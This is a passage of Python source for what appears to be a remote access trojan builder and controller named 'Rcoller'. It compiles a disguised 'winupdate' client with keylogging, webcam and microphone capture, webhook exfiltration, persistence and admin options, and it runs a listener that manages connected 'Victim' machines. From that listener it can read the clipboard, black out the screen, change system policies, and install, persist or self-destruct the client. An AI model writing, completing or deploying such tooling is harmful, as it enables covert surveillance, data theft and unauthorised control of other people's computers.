            messagebox.showerror("Rcoller", "Port out of range")
            return
        if self.v_cam.get():
            missing = [m for m in ("cv2", "numpy") if not _importable(m)]
            if missing:
                messagebox.showerror(
                    "Rcoller",
                    "Webcam is ticked but %s can't be imported by the "
                    "builder's Python.\n\nInstall them first:\n\n"
                    "  %s -m pip install opencv-python numpy\n\n"
                    "If you are running the builder from a frozen exe, build "
                    "from the .py with a real Python instead."
                    % (", ".join(missing), py_exe()))
                return
        base = self.v_name.get().strip() or "winupdate"
        dual = self.v_dual.get()
        name = (base + "-dual") if dual else base
        out = filedialog.askdirectory(title="Output folder")
        if not out:
            return
        cfg = {"port": port, "name": base,
               "host": self.v_host.get().strip(),
               "webhook": self.v_webhook.get().strip(),
               "webhook2": self.v_webhook2.get().strip(),
               "loc": self.v_loc.get().lower(),
               "admin": self.v_admin.get(), "keylog": self.v_keylog.get(),
               "kl_letters": self.v_kl_letters.get(),
               "kl_numbers": self.v_kl_numbers.get(),
               "kl_special": self.v_kl_special.get(),
               "kl_ctrl": self.v_kl_ctrl.get(),
               "kl_tabs": self.v_kl_tabs.get(),
               "cam": self.v_cam.get(), "mic": self.v_mic.get(),
               "debug": bool(self.v_console.get()),
               "persist": True}
        blob = base64.b64encode(json.dumps(cfg).encode()).decode()
        work = os.path.join(BUILD_CACHE, name)
        shutil.rmtree(work, ignore_errors=True)
        os.makedirs(work, exist_ok=True)

        if dual:
            ctl = own_source()
            if not ctl:
                messagebox.showerror("Rcoller",
                                     "Dualhook needs the builder started "
                                     "from its .py source.")
                return
            with open(os.path.join(work, "rcoller_client.py"), "w",
                      encoding="utf-8") as f:
                f.write(CLIENT_SRC.replace("@@CFG@@", blob))
            with open(os.path.join(work, "rcoller_ctl.py"), "w",
                      encoding="utf-8") as f:
                f.write(ctl)
            with open(os.path.join(work, "dual.py"), "w",
                      encoding="utf-8") as f:
                f.write(DUAL_SRC)
            src = os.path.join(work, "dual.py")
            console = True
        else:
            src = os.path.join(work, name + ".py")
            with open(src, "w", encoding="utf-8") as f:
                f.write(CLIENT_SRC.replace("@@CFG@@", blob))
            console = bool(self.v_console.get())

        self.show("build")
        self.status.set("Building...")
        threading.Thread(target=self._compile,
                         args=(src, out, name, console), daemon=True).start()

    def _compile(self, src, out, name, console):
        t0 = time.time()
        args = [py_exe(), "-m", "PyInstaller", "--noconfirm", "--clean",
                "--onefile", "--name", name, "--distpath", out,
                "--workpath", os.path.join(BUILD_CACHE, "work"),
                "--specpath", os.path.join(BUILD_CACHE, "spec"),
                "--runtime-tmpdir", "%TEMP%\\rc%rnd%"]
        args.append("--console" if console else "--windowed")
        if not self.v_cam.get():
            for m in ("cv2", "numpy", "PIL"):
                args += ["--exclude-module", m]
        else:
            args += ["--noupx", "--collect-all", "cv2",
                     "--hidden-import", "numpy"]
        for m in EXCLUDES:
            args += ["--exclude-module", m]
        args.append(src)
        self.root.after(0, self.blog, "[*] compiling...")
        try:
            p = subprocess.Popen(args, stdout=subprocess.PIPE,
                                 stderr=subprocess.STDOUT,
                                 creationflags=CREATE_NO_WINDOW)
            for line in p.stdout:
                self.root.after(0, self.blog,
                                line.decode("mbcs", "replace").rstrip())
            rc = p.wait()
        except Exception as e:
            rc = 1
            self.root.after(0, self.blog, "[!] %s" % e)
        self.root.after(0, self._built, rc, out, name, time.time() - t0)

    def _built(self, rc, out, name, secs):
        self.status.set("Idle")
        self.blog("[*] finished in %.1fs" % secs)
        if rc != 0:
            messagebox.showerror("Rcoller", "Build failed, see log")
            return
        path = os.path.join(out, name + ".exe")
        if not os.path.exists(path):
            messagebox.showerror("Rcoller", "EXE missing")
            return
        if messagebox.askyesno("Rcoller", "Built:\n%s\n\nRun it now?" % path):
            try:
                os.startfile(path)
            except Exception:
                pass

    def build_settings(self):
        f = self.pages["settings"]
        card = ttk.Frame(f, style="Card.TFrame")
        card.pack(side="left", fill="y", padx=(0, 10))
        ttk.Label(card, text="Appearance", style="Card.TLabel",
                  font=self.bold).pack(anchor="w", padx=12, pady=(12, 6))
        ttk.Label(card, text="Theme", style="Card.TLabel").pack(anchor="w",
                                                                padx=12)
        cb = ttk.Combobox(card, textvariable=self.v_theme, values=THEME_ORDER,
                          state="readonly", width=18)
        cb.pack(padx=12, pady=4)
        cb.bind("<<ComboboxSelected>>", lambda e: self.theme_changed())
        ttk.Label(card, text="Accent", style="Card.TLabel").pack(anchor="w",
                                                                 padx=12)
        ac = ttk.Combobox(card, textvariable=self.v_accent,
                          values=tuple(ACCENTS), state="readonly", width=18)
        ac.pack(padx=12, pady=4)
        ac.bind("<<ComboboxSelected>>", lambda e: self.theme_changed())
        ttk.Label(card, text="Font size", style="Card.TLabel").pack(anchor="w",
                                                                    padx=12)
        ttk.Spinbox(card, from_=8, to=18, textvariable=self.v_font, width=6,
                    command=self.font_changed).pack(anchor="w", padx=12,
                                                    pady=(4, 12))

        live = ttk.Frame(f, style="Card.TFrame")
        live.pack(side="left", fill="y")
        ttk.Label(live, text="Live config", style="Card.TLabel",
                  font=self.bold).pack(anchor="w", padx=12, pady=(12, 6))
        ttk.Label(live, text="Push to selected client", style="Card.TLabel",
                  font=self.small).pack(anchor="w", padx=12)
        for label, var in (("Webhook", self.l_webhook),
                           ("Webhook 2", self.l_webhook2)):
            ttk.Label(live, text=label, style="Card.TLabel").pack(
                anchor="w", padx=12, pady=(8, 0))
            ttk.Entry(live, textvariable=var, width=40).pack(padx=12)
        ttk.Button(live, text="Push", style="Accent.TButton",
                   command=self.push_live).pack(anchor="w", padx=12, pady=12)
        ttk.Button(live, text="Save as build defaults",
                   command=self.save_build_defaults).pack(anchor="w", padx=12)

    def theme_changed(self):
        UI["theme"] = THEME_LABELS.get(self.v_theme.get(), "dark")
        UI["accent"] = self.v_accent.get()
        save_ui()
        self.apply_theme()

    def font_changed(self):
        try:
            UI["font"] = int(self.v_font.get())
        except Exception:
            return
        save_ui()
        self._style()
        self.apply_theme()

    def push_live(self):
        if self.sel:
            self.sel.js({"t": "live", "webhook": self.l_webhook.get(),
                         "webhook2": self.l_webhook2.get(),
                         "keylog": self.v_keylog.get(),
                         "kl_letters": self.v_kl_letters.get(),
                         "kl_numbers": self.v_kl_numbers.get(),
                         "kl_special": self.v_kl_special.get(),
                         "kl_ctrl": self.v_kl_ctrl.get(),
                         "kl_tabs": self.v_kl_tabs.get()})

    def need(self):
        if not self.sel:
            self.status.set("select a device first")
            return False
        return True

    def ask_msg(self):
        if self.need():
            s = simpledialog.askstring("Message", "Text:")
            if s:
                self.sel.js({"t": "msg", "o": s})

    def ask_clip(self):
        if self.need():
            s = simpledialog.askstring("Clipboard", "Text to set:")
            if s is not None:
                self.sel.js({"t": "clip", "s": s})

    def get_clip(self):
        if self.need():
            self.sel.js({"t": "getclip"})

    def black(self):
        if self.need():
            self.sel.js({"t": "black"})

    def client_log(self):
        if self.need():
            self.sel.js({"t": "log"})

    def install(self):
        if self.need():
            self.sel.js({"t": "install"})

    def persist(self):
        if self.need():
            self.sel.js({"t": "persist"})

    def unpersist(self):
        if self.need():
            self.sel.js({"t": "unpersist"})

    def policy(self, key, on):
        if self.need():
            self.sel.js({"t": "pol", "k": key, "on": on})

    def selfdestruct(self):
        if self.need():
            self.sel.js({"t": "selfdestruct"})

    def remove(self):
        if not self.need():
            return
        v = self.sel
        if not messagebox.askyesno(
                "Full remove", "Kill %s and delete everything?"
                % v.info.get("name", "client")):
            return
        v.js({"t": "remove"})

    def apply_port(self):
        try:
            p = int(self.v_port_field.get())
        except Exception:
            messagebox.showerror("Rcoller", "Bad port")
            return
        if not 1 <= p <= 65535:
            messagebox.showerror("Rcoller", "Port out of range")
            return
        self.port = p
        self.start_server()

    def start_server(self):
        try:
            if self.srv:
                self.srv.close()
        except Exception:
            pass
        self.srv = None
        base = self.port
        for off in range(0, 12):
            p = base + off
            if p > 65535:
                break
            s = socket.socket()
            try:
                try:
                    s.setsockopt(socket.SOL_SOCKET,
                                 socket.SO_EXCLUSIVEADDRUSE, 1)
                except Exception:
                    s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
                s.bind(("0.0.0.0", p))
                s.listen(16)
            except Exception:
                try:
                    s.close()
                except Exception:
                    pass
                continue
            self.srv = s
            self.port = p
            self.v_port_field.set(str(p))
            threading.Thread(target=self.accept_loop, daemon=True).start()
            break
        if not self.srv:
            self.status.set("no free port from %d" % base)
            return
        self.status.set("listening on %d" % self.port)
        if self.bc:
            self.bc.on = False
        self.bc = Broadcaster(self)
        self.bc.start()

    def accept_loop(self):
        while True:
            try:
                c, a = self.srv.accept()
            except Exception:
                return
            try:
                c.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
            except Exception:
                pass
            v = Victim(self, c, a)
            threading.Thread(target=v.reader, daemon=True).start()

    def quit(self):
        self.kl_stop_poll()
        if self.bc:
            self.bc.on = False
        for v in list(self.victims.values()):
            try:
                v.alive = False
                v.sock.close()
            except Exception:
                pass
        try:
            if self.srv:
                self.srv.close()
        except Exception:
            pass
        try:
            self.root.destroy()
        except Exception:
            pass


_u32 = ctypes.WinDLL("user32", use_last_error=True)
_u32.SetForegroundWindow.argtypes = [ctypes.c_void_p]
_u32.BringWindowToTop.argtypes = [ctypes.c_void_p]
_u32.ShowWindow.argtypes = [ctypes.c_void_p, ctypes.c_int]


def _say(msg):
    try:
        if sys.stderr is not None:
            sys.stderr.write(msg + "\n")
            sys.stderr.flush()
    except Exception:
        pass


def force_front(root):
    for step in ("deiconify", "state", "lift"):
        try:
            if step == "deiconify":
                root.deiconify()
            elif step == "state":
                root.state("normal")
            else:
                root.lift()
        except Exception:
            pass
    try:
        root.attributes("-topmost", True)
        root.after(4000, lambda: _untop(root))
    except Exception:
        pass
    try:
        hwnd = int(root.frame(), 16)
        _u32.ShowWindow(hwnd, 5)
        _u32.SetForegroundWindow(hwnd)
        _u32.BringWindowToTop(hwnd)
        return True
    except Exception:
        return False


def _untop(root):
    try:
        root.attributes("-topmost", False)
    except Exception:
        pass


def own_source():
    try:
        with open(os.path.abspath(__file__), encoding="utf-8") as f:
            s = f.read()
    except Exception:
        return ""
    if "class App" not in s or "CLIENT_SRC" not in s:
        return ""
    i = s.rfind("\nif __name__")
    return s[:i] if i > 0 else s


def run_app(on_ready=None):
    root = tk.Tk()
    root.withdraw()
    try:
        app = App(root)
    except Exception:
        tb = traceback.format_exc()
        _say(tb)
        try:
            root.destroy()
        except Exception:
            pass
        raise

    def handler(exc, val, tb):
        txt = "".join(traceback.format_exception(exc, val, tb))
        _say(txt)
        try:
            last = txt.strip().splitlines()[-1]
            app.logline("[!] tk: %s" % last)
        except Exception:
            pass

    root.report_callback_exception = handler
    root.update_idletasks()
    root.update()
    force_front(root)

    def recheck():
        try:
            if not root.winfo_viewable():
                force_front(root)
        except Exception:
            pass

    root.after(2500, recheck)
    if on_ready:
        root.after(1200, on_ready)
    root.mainloop()


def crash_box(txt):
    try:
        root = tk.Tk()
        root.title("Rcoller - crash")
        t = tk.Text(root, width=110, height=26, bg="#0b0b0f", fg="#e9e9f0")
        t.pack(fill="both", expand=True)
        t.insert("1.0", txt)
        tk.Button(root, text="Close", command=root.destroy).pack(fill="x")
        root.mainloop()
    except Exception:
        sys.stderr.write(txt)


if __name__ == "__main__":
    load_ui()
    try:
        run_app()
    except Exception:
        crash_box(traceback.format_exc())
